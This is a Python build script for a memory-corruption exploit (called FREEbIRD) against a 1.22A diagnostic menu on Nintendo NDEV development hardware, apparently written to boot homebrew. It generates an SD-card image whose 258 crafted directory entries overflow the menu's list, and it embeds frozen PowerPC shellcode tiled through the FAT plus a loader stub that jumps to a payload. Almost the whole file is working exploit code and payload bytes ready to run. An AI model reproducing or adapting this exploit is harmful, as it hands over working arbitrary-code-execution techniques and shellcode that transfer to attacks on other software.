#!/usr/bin/env python3
"""
freebird_build.py  --  portable, from-scratch SD-image builder for the
diag/dev-menu 1.22A "list overflow" (FREEbIRD) exploit on NDEV/RVT hardware.

  * No base image required -- generates the whole FAT32 card image itself.
  * No separate binary needed except the savezelda loader (same loader.bin as
    the writin'dirdy 1.10 release, sha1 e79af9fe...). Pass --loader to override;
    by default it is read from beside this script or ./loader.bin.
  * --elf drops in any homebrew ELF (shipped to the card root as BOOT.ELF).

The only frozen, hardware-verified bytes carried in this script are the exploit
payload itself: the 1024-byte FAT "weapon tile" (FAT_TILE) and the 416-byte
root-resident loader stub (WEAPON_WINDOW). Both are PPC code/data, carried as
source word lists -- not an opaque blob and not a base image. Everything else
(MBR, BPB, FSInfo, the 258 overflow directories, the FAT chains, BOOT.ELF) is
generated here.

Usage:
    python3 freebird_build.py --elf myhomebrew.elf -o card.img
    python3 freebird_build.py --elf boot.elf --loader loader.bin -o card.img

Then flash the WHOLE card.img to an SD card (dd / Win32DiskImager -- it is an
image, not a file copy), power-cycle the NDEV, reset+Z into the dev menu, and
open the SD menu. Listing the card's root overflows the menu's directory list;
the planted context runs the stub, which loads savezelda ("A:/p"), which loads
BOOT.ELF from the card root.

----------------------------------------------------------------------------
HOW THE EXPLOIT WORKS  (build 1.22A list-overflow / FREEbIRD)

1. THE BUG.  The menu reads the card's root directory into a fixed-size list.
   The root here holds 258 directory entries ("0000".."0256" plus one crafted
   entry); enumerating the 258th overruns the list and the saved context.

2. THE WEAPON IS THE FAT.  The overrun redirects execution into the FAT, which
   is resident in the driver's FAT cache at a known address. The whole FAT is
   tiled with a 1024-byte PPC stub (FAT_TILE), repeated 258 times, so execution
   lands in a copy wherever it enters. Real file chains (root, savezelda, the
   258 dir clusters, BOOT.ELF) are allocated ONLY on "safe residues"
   (cluster % 128 in {0..19, 92, 93}); the tile is zero at those positions, so
   laying chains there never disturbs the weapon.

3. THE LOADER STUB.  A second copy of the stub (WEAPON_WINDOW) sits in the last
   two root clusters at offset [0x60:0x200]. It fopen()s "A:/p" with the menu's
   own file I/O, reads it to 0x81740000 (cap 0x817C0000), copies it to MEM2 at
   0x90000020, and jumps -- that is savezelda, which brings up video, reads
   BOOT.ELF off the card with its own FAT driver, and runs it. Same savezelda
   endgame as writin'dirdy 1.10.

Build-specific: these bytes are build 1.22A. Does nothing on retail Wii or any
other menu revision. Flashing erases the whole SD card.
----------------------------------------------------------------------------
"""
import struct, argparse, hashlib, sys
from pathlib import Path

# ----- geometry (matches the proven stub exactly) --------------------------
SECTOR     = 512
PART_START = 2048
TOTSEC32   = 67064                  # partition sectors (~32.7 MiB)
RSVD, NFATS, FATSZ, SPC, DATA_SEC = 32, 2, 516, 1, 1064
IMG_SECTORS = PART_START + TOTSEC32
NCL = TOTSEC32 - DATA_SEC           # 66000 data clusters
ROOT_CLUS0 = 2

# ----- exploit layout constants (build 1.22A list-overflow) -----------------
SAFE_RES = set(range(0, 20)) | {92, 93}     # cluster % 128 that chains may use
NDIRS    = 258                              # directory entries that overflow the list
TILE_ENT = 256                              # FAT entries per weapon tile (1024 B)
LOADER_SHA1 = "e79af9feff38ce2ec217efce228a888d0a7b1166"   # savezelda loader.bin ('p')
CRAFTED_NAME = bytes.fromhex("c14ecfd0") + b"       "       # 258th dir entry name (11 B)
DUMMY_NAME   = b"~DUMMY     "                               # filler file entry before the window
# ----- fake-context bytes sprayed into specific root dirents (part of the weapon).
# The menu copies each dirent into a list element; on overflow these land in the
# saved context. Applied by list index:
#   index % 16 == 5                 -> META_8EAD at dirent offset 0x0C (16 entries)
#   index % 16 == 7 and index >=151 -> ADDR_LAND at dirent offset 0x10 (7 entries)
META_8EAD = bytes.fromhex("8ead00088ead000c")               # 8 B @ dirent 0x0C (i%16==5)
MARK_0246 = bytes.fromhex("30323436")                       # 4 B @ dirent 0x1C (i%16==6, i>=150)
ADDR_LAND = bytes.fromhex("814ee72c")                       # 4 B @ dirent 0x10 (i%16==7, i>=151)
FAT0, FAT1   = 0x0FFFFFF8, 0xFFFFFFFF                       # reserved FAT entries (verbatim)
EOC          = 0x0FFFFFFF

# ----- FROZEN WEAPON 1: the FAT tile (1024 bytes = 256 little-endian FAT entries).
# Repeated 258x to fill the FAT; PPC stub at the non-safe-residue positions, zero
# at the safe residues. This is the payload the list overflow jumps into.
FAT_TILE = [
    0x00000000, 0x00000000, 0x00000000, 0x00000000, 0x00000000, 0x00000000,
    0x00000000, 0x00000000, 0x00000000, 0x00000000, 0x00000000, 0x00000000,
    0x00000000, 0x00000000, 0x00000000, 0x00000000, 0x00000000, 0x00000000,
    0x00000000, 0x00000000, 0x7481803c, 0x50d8847c, 0x7481603c, 0xa4506338,
    0x01e7bf4b, 0x28010048, 0x00000048, 0x00000000, 0xfce64e81, 0x00000000,
    0x01000000, 0x00000000, 0x00000000, 0x00000000, 0x40e74e81, 0x702f3a41,
    0x00007200, 0x00000000, 0x00000000, 0x00000000, 0x00000000, 0x0d782552,
    0x0000000a, 0x08000001, 0xece64e81, 0x00000000, 0x00000000, 0x00000000,
    0x4f81203d, 0xcce62939, 0x7481403d, 0x4c504a61, 0x6c006039, 0xa603697d,
    0x04008985, 0x04008a95, 0xf8ff0042, 0x34fe4a39, 0x0e006039, 0xa603697d,
    0x20004a39, 0xac50007c, 0xac57007c, 0xf4ff0042, 0xac04007c, 0x2c01004c,
    0x4f81203d, 0x7481403d, 0x20514a39, 0xe4de4991, 0x00006038, 0x2000804e,
    0x7481603c, 0x8c506338, 0x7481803c, 0x91508438, 0x51bfc24b, 0x0000032c,
    0x30ff8241, 0x781b7a7c, 0x7481603f, 0x0040a03b, 0x78db637f, 0x01008038,
    0x78eba57f, 0x78d3467f, 0x59bfc24b, 0x141a7b7f, 0x40e8037c, 0xecfe8240,
    0xe0ffff4b, 0x00000000, 0x00000000, 0x00000000, 0x60343581, 0x60343581,
    0x60343581, 0x60343581, 0x60343581, 0x7481c03e, 0xfcffd63a, 0x0090a03e,
    0x1c00b562, 0x7481803e, 0x50d8747e, 0xbef07256, 0xa603497e, 0x04003686,
    0x04003596, 0xf8ff0042, 0x1f00533a, 0x7ed95256, 0xa603497e, 0x0090a03e,
    0x2000b53a, 0xaca8007c, 0xacaf007c, 0xf4ff0042, 0xac04007c, 0x2c01004c,
    0x0090c03f, 0x2000de63, 0xa603c87f, 0x2000804e, 0x00000000, 0x00000000,
    0x00000000, 0x00000000, 0x00000000, 0x00000000, 0x00000000, 0x00000000,
    0x00000000, 0x00000000, 0x00000000, 0x00000000, 0x00000000, 0x00000000,
    0x00000000, 0x00000000, 0x00000000, 0x00000000, 0x00000000, 0x00000000,
    0x00000000, 0x00000000, 0x00000000, 0x00000000, 0x7481803c, 0x50d8847c,
    0x7481603c, 0xa4506338, 0x01e7bf4b, 0x28010048, 0x00000048, 0x00000000,
    0xfce64e81, 0x00000000, 0x01000000, 0x00000000, 0x00000000, 0x00000000,
    0x40e74e81, 0x702f3a41, 0x00007200, 0x00000000, 0x00000000, 0x00000000,
    0x00000000, 0x0d782552, 0x0000000a, 0x08000001, 0xece64e81, 0x00000000,
    0x00000000, 0x00000000, 0x4f81203d, 0xcce62939, 0x7481403d, 0x4c504a61,
    0x6c006039, 0xa603697d, 0x04008985, 0x04008a95, 0xf8ff0042, 0x34fe4a39,
    0x0e006039, 0xa603697d, 0x20004a39, 0xac50007c, 0xac57007c, 0xf4ff0042,
    0xac04007c, 0x2c01004c, 0x4f81203d, 0x7481403d, 0x20514a39, 0xe4de4991,
    0x00006038, 0x2000804e, 0x7481603c, 0x8c506338, 0x7481803c, 0x91508438,
    0x51bfc24b, 0x0000032c, 0x30ff8241, 0x781b7a7c, 0x7481603f, 0x0040a03b,
    0x78db637f, 0x01008038, 0x78eba57f, 0x78d3467f, 0x59bfc24b, 0x141a7b7f,
    0x40e8037c, 0xecfe8240, 0xe0ffff4b, 0x00000000, 0x00000000, 0x00000000,
    0x60343581, 0x60343581, 0x60343581, 0x60343581, 0x60343581, 0x7481c03e,
    0xfcffd63a, 0x0090a03e, 0x1c00b562, 0x7481803e, 0x50d8747e, 0xbef07256,
    0xa603497e, 0x04003686, 0x04003596, 0xf8ff0042, 0x1f00533a, 0x7ed95256,
    0xa603497e, 0x0090a03e, 0x2000b53a, 0xaca8007c, 0xacaf007c, 0xf4ff0042,
    0xac04007c, 0x2c01004c, 0x0090c03f, 0x2000de63, 0xa603c87f, 0x2000804e,
    0x00000000, 0x00000000, 0x00000000, 0x00000000,
]
assert len(FAT_TILE) == TILE_ENT

# ----- FROZEN WEAPON 2: the root-resident loader stub (416 bytes = 104 big-endian
# PPC words). Lives at [0x60:0x200] of the last two root clusters. Opens "A:/p"
# (savezelda), stages it, copies to 0x90000020, and jumps.
WEAPON_WINDOW_WORDS = [
    0x413a2f70, 0x00207200, 0x3c60814f, 0x3863eee0, 0x3c80814f, 0x3884eee6,
    0x4be82189, 0x2c030000, 0x418200b0, 0x7c7a1b78, 0x3f608174, 0x3ba04000,
    0x3f80817c, 0x7f63db78, 0x38800001, 0x7fa5eb78, 0x7f46d378, 0x4be8218d,
    0x7f7b1a14, 0x8ead0008, 0x8ead000c, 0x7c1be040, 0x40800008, 0x4bffffd8,
    0x3c808174, 0x7c84d850, 0x3c60814f, 0x3863ef88, 0x4be54811, 0x480000c4,
    0x20202020, 0x30323436, 0x20202020, 0x20202020, 0x20202020, 0x20202020,
    0x814ee72c, 0x20202020, 0x20202020, 0x20202020, 0x01000008, 0x814eefa0,
    0x5225780d, 0x0a002020, 0x20202020, 0x20202020, 0x20202020, 0x20202020,
    0x20202020, 0x814eefe0, 0x20202020, 0x20200001, 0x7c641b78, 0x3c60814f,
    0x3863ef88, 0x4be547a5, 0x48000000, 0x20202020, 0x20202020, 0x20202020,
    0x20202020, 0x20202020, 0x20202020, 0x20202020, 0x20202020, 0x20202020,
    0x20202020, 0x814eec14, 0x20202020, 0x20202020, 0x20202020, 0x20202020,
    0x20202020, 0x20202020, 0x20202020, 0x20202020, 0x20202020, 0x20202020,
    0x3ec08174, 0x3ea09000, 0x62b50020, 0x3e808174, 0x7e74d850, 0x3a400000,
    0x7c129800, 0x40800014, 0x7e3690ae, 0x7e3591ae, 0x3a520001, 0x4bffffec,
    0x3a400000, 0x7c129800, 0x40800014, 0x7c1590ac, 0x7c1597ac, 0x3a520020,
    0x4bffffec, 0x7c0004ac, 0x4c00012c, 0x3fc09000, 0x63de0020, 0x7fc803a6,
    0x4e800020, 0x48000000,
]
WEAPON_WINDOW = b"".join(struct.pack(">I", w) for w in WEAPON_WINDOW_WORDS)
assert len(WEAPON_WINDOW) == 416

# ----- FAT32 reserved structures (generated, byte-for-byte as the proven stub) -
def build_mbr():
    s = bytearray(SECTOR)
    pe = bytearray(16)
    pe[0]=0x00; pe[1:4]=bytes.fromhex('feffff'); pe[4]=0x0C; pe[5:8]=bytes.fromhex('feffff')
    struct.pack_into('<I', pe, 8, PART_START); struct.pack_into('<I', pe, 12, TOTSEC32)
    s[0x1BE:0x1CE]=pe; s[0x1FE:0x200]=b'\x55\xaa'; return bytes(s)

def build_bpb():
    s = bytearray(SECTOR)
    s[0:3]=bytes.fromhex('eb5a90'); s[3:11]=b'MSWIN4.1'
    struct.pack_into('<H', s, 0x0B, SECTOR); s[0x0D]=SPC
    struct.pack_into('<H', s, 0x0E, RSVD); s[0x10]=NFATS; s[0x15]=0xF8
    struct.pack_into('<H', s, 0x18, 9); struct.pack_into('<H', s, 0x1A, 2)
    struct.pack_into('<I', s, 0x1C, PART_START)        # hidden sectors
    struct.pack_into('<I', s, 0x20, TOTSEC32)
    struct.pack_into('<I', s, 0x24, FATSZ)
    struct.pack_into('<I', s, 0x2C, ROOT_CLUS0)        # root cluster
    struct.pack_into('<H', s, 0x30, 1); struct.pack_into('<H', s, 0x32, 6)
    s[0x40]=0x80; s[0x42]=0x29
    struct.pack_into('<I', s, 0x43, 0x1a053106)        # volume id
    s[0x47:0x50]=b'DOLPHINSD'; s[0x52:0x5A]=b'FAT32   '  # label NUL-padded; fs type
    s[0x1FE:0x200]=b'\x55\xaa'; return bytes(s)

def build_fsinfo():
    s = bytearray(SECTOR)
    struct.pack_into('<I', s, 0x000, 0x41615252)
    struct.pack_into('<I', s, 0x1E4, 0x61417272)
    struct.pack_into('<I', s, 0x1E8, 65999)            # free count (as original)
    struct.pack_into('<I', s, 0x1EC, 3)                # next free hint
    struct.pack_into('<I', s, 0x1FC, 0xAA550000); return bytes(s)

def build_reserved():
    r = bytearray(RSVD*SECTOR)
    bpb = build_bpb(); fsi = build_fsinfo()
    r[0:SECTOR]=bpb; r[SECTOR:2*SECTOR]=fsi             # BPB + FSInfo
    r[6*SECTOR:7*SECTOR]=bpb                            # boot backup (sector 6)
    # NOTE: sector 7 is left zero, matching the proven stub (no FSInfo backup).
    return bytes(r)

# ----- dirents --------------------------------------------------------------
def dirent(name11, attr, clus, size):
    e = bytearray(32); e[0:11]=name11; e[11]=attr
    e[0x14:0x16]=struct.pack('<H', (clus>>16)&0xFFFF)
    e[0x1A:0x1C]=struct.pack('<H', clus&0xFFFF)
    e[0x1C:0x20]=struct.pack('<I', size); return bytes(e)

def dir_cluster(self_clus):
    """A numbered sub-directory: just '.' and '..'."""
    sec = bytearray(SECTOR)
    sec[0x00:0x20]=dirent(b'.          ', 0x10, self_clus, 0)
    sec[0x20:0x40]=dirent(b'..         ', 0x10, ROOT_CLUS0, 0)
    return bytes(sec)

# ----- safe-residue allocator (the whole card's layout is deterministic) -----
def take_safe(start, n):
    """Return the next n clusters >= start whose residue mod 128 is 'safe',
    and the cluster to continue from."""
    out=[]; c=start
    while len(out) < n:
        if (c % 128) in SAFE_RES:
            out.append(c)
        c += 1
        if c >= NCL+2:
            sys.exit("ran out of safe-residue clusters -- homebrew too large")
    return out, c

def find_loader(arg):
    cands=[]
    if arg: cands.append(Path(arg))
    here=Path(__file__).resolve().parent
    cands += [here/'loader.bin', Path.cwd()/'loader.bin', here/'p', Path.cwd()/'p']
    for p in cands:
        if p.is_file(): return p.read_bytes(), p
    sys.exit("savezelda loader not found. Put loader.bin next to this script or pass --loader PATH.\n"
             "(Same loader.bin as the writin'dirdy 1.10 release; sha1 "+LOADER_SHA1+")")

def clus_off(n): return PART_START*SECTOR + (DATA_SEC+n-2)*SECTOR

# ----- main ------------------------------------------------------------------
def main():
    ap=argparse.ArgumentParser(description="Portable FREEbIRD list-overflow SD image builder (diag 1.22A).")
    ap.add_argument('--elf', required=True, help='homebrew ELF to boot (shipped as BOOT.ELF)')
    ap.add_argument('-o','--out', default='freebird_card.img', help='output image path')
    ap.add_argument('--loader', help="path to savezelda loader.bin (default: beside this script, or ./loader.bin)")
    a=ap.parse_args()

    elf=Path(a.elf).read_bytes()
    if elf[:4]!=b'\x7fELF': sys.exit("--elf is not an ELF file")
    loader, loader_path = find_loader(a.loader)
    if hashlib.sha1(loader).hexdigest()!=LOADER_SHA1:
        print("warning: loader sha1 != the known-good savezelda loader.bin", file=sys.stderr)

    # ---- deterministic allocation: dirs, savezelda, BOOT.ELF, root continuation
    be_clusters = (len(elf)+SECTOR-1)//SECTOR
    p_clusters  = (len(loader)+SECTOR-1)//SECTOR
    dirs, nxt   = take_safe(3, NDIRS)              # 258 numbered-dir clusters
    pch,  nxt   = take_safe(nxt, p_clusters)       # savezelda 'p'
    bch,  nxt   = take_safe(nxt, be_clusters)      # BOOT.ELF
    rootc,nxt   = take_safe(nxt, 17)               # root continuation (17 more)
    root_chain  = [ROOT_CLUS0] + rootc             # 18 clusters total

    img=bytearray(IMG_SECTORS*SECTOR)
    img[0:SECTOR]=build_mbr()
    img[PART_START*SECTOR:PART_START*SECTOR+RSVD*SECTOR]=build_reserved()

    # ---- FAT: tile the weapon, then overlay chains on safe residues ----
    nentries=FATSZ*SECTOR//4
    fat=bytearray(FATSZ*SECTOR)
    for i in range(nentries):
        struct.pack_into('<I', fat, i*4, FAT_TILE[i % TILE_ENT])
    def setfat(cl, val): struct.pack_into('<I', fat, cl*4, val & 0xFFFFFFFF)
    setfat(0, FAT0); setfat(1, FAT1)
    for c in dirs: setfat(c, EOC)                  # each numbered dir is single-cluster
    for ch in (pch, bch, root_chain):
        for x,y in zip(ch, ch[1:]): setfat(x, y)
        setfat(ch[-1], EOC)
    for n in range(NFATS):
        o=(PART_START+RSVD+n*FATSZ)*SECTOR
        img[o:o+len(fat)]=fat

    # ---- root directory: 258 dir entries + DUMMY + loader stub + p + BOOT.ELF
    root=bytearray(len(root_chain)*SECTOR)
    off=0
    for i in range(NDIRS):
        name = ("%04d" % i).encode().ljust(11) if i < NDIRS-1 else CRAFTED_NAME
        de = bytearray(dirent(name, 0x10, dirs[i], 0))
        if i % 16 == 5:                      # sprayed fake-context metadata
            de[0x0C:0x14] = META_8EAD
        if i % 16 == 6 and i >= 150:         # sprayed marker in the size field
            de[0x1C:0x20] = MARK_0246
        if i % 16 == 7 and i >= 151:         # sprayed landing address
            de[0x10:0x14] = ADDR_LAND
        root[off:off+32]=de; off+=32
    root[off:off+32]=dirent(DUMMY_NAME, 0x20, 0, 0); off+=32   # filler, then the window starts
    # loader-stub window at [0x60:0x200] of the LAST TWO root clusters
    def put_window(cluster_index):
        base=cluster_index*SECTOR
        root[base+0x60:base+0x200]=WEAPON_WINDOW
    put_window(len(root_chain)-2)
    put_window(len(root_chain)-1)
    # p + BOOT.ELF dirents + end marker, in the last root cluster below the window
    last=(len(root_chain)-1)*SECTOR
    root[last+0x00:last+0x20]=dirent(b'p          ', 0x20, pch[0], len(loader))
    root[last+0x20:last+0x40]=dirent(b'BOOT    ELF', 0x20, bch[0], len(elf))
    # root[last+0x40 : last+0x60] stays 0x00 -> end of root enumeration
    # scatter root content across its (fragmented) cluster chain
    for i, c in enumerate(root_chain):
        img[clus_off(c):clus_off(c)+SECTOR]=root[i*SECTOR:(i+1)*SECTOR]

    # ---- the 258 numbered sub-directory clusters ('.'/'..') ----
    for c in dirs:
        img[clus_off(c):clus_off(c)+SECTOR]=dir_cluster(c)
    # the crafted (258th) dir's own cluster carries the fake-context metadata in slot 5
    craft=clus_off(dirs[NDIRS-1])
    img[craft+5*32+0x0C:craft+5*32+0x14]=META_8EAD

    # ---- savezelda 'p' and BOOT.ELF payloads ----
    for i, c in enumerate(pch):
        img[clus_off(c):clus_off(c)+SECTOR]=loader[i*SECTOR:(i+1)*SECTOR].ljust(SECTOR, b'\x00')
    for i, c in enumerate(bch):
        img[clus_off(c):clus_off(c)+SECTOR]=elf[i*SECTOR:(i+1)*SECTOR].ljust(SECTOR, b'\x00')

    # ---- self-verification (structure + frozen weapon intact) ----
    assert len(img)==IMG_SECTORS*SECTOR
    # the FAT weapon tile is untouched at every non-safe-residue entry
    for i in range(2, nentries):
        if (i % 128) not in SAFE_RES:
            assert struct.unpack_from('<I', img, (PART_START+RSVD)*SECTOR+i*4)[0]==FAT_TILE[i%TILE_ENT]
    # the loader-stub window is present in both of the last two root clusters
    for c in root_chain[-2:]:
        assert img[clus_off(c)+0x60:clus_off(c)+0x200]==WEAPON_WINDOW
    Path(a.out).write_bytes(img)
    print("wrote %s  (%d bytes, %.1f MiB)" % (a.out, len(img), len(img)/2**20))
    print("  overflow dirs : %d (0000..0256 + 1 crafted)" % NDIRS)
    print("  savezelda 'p' : %s  (%d bytes @ cluster %d)" % (loader_path, len(loader), pch[0]))
    print("  BOOT.ELF      : %s  (%d bytes, %d clusters @ cluster %d)" % (a.elf, len(elf), be_clusters, bch[0]))
    print("  root chain    : %d clusters, loader stub in the last two" % len(root_chain))
    print("Flash the whole image to SD, power-cycle, reset+Z, open the SD menu.")

if __name__=='__main__':
    main()
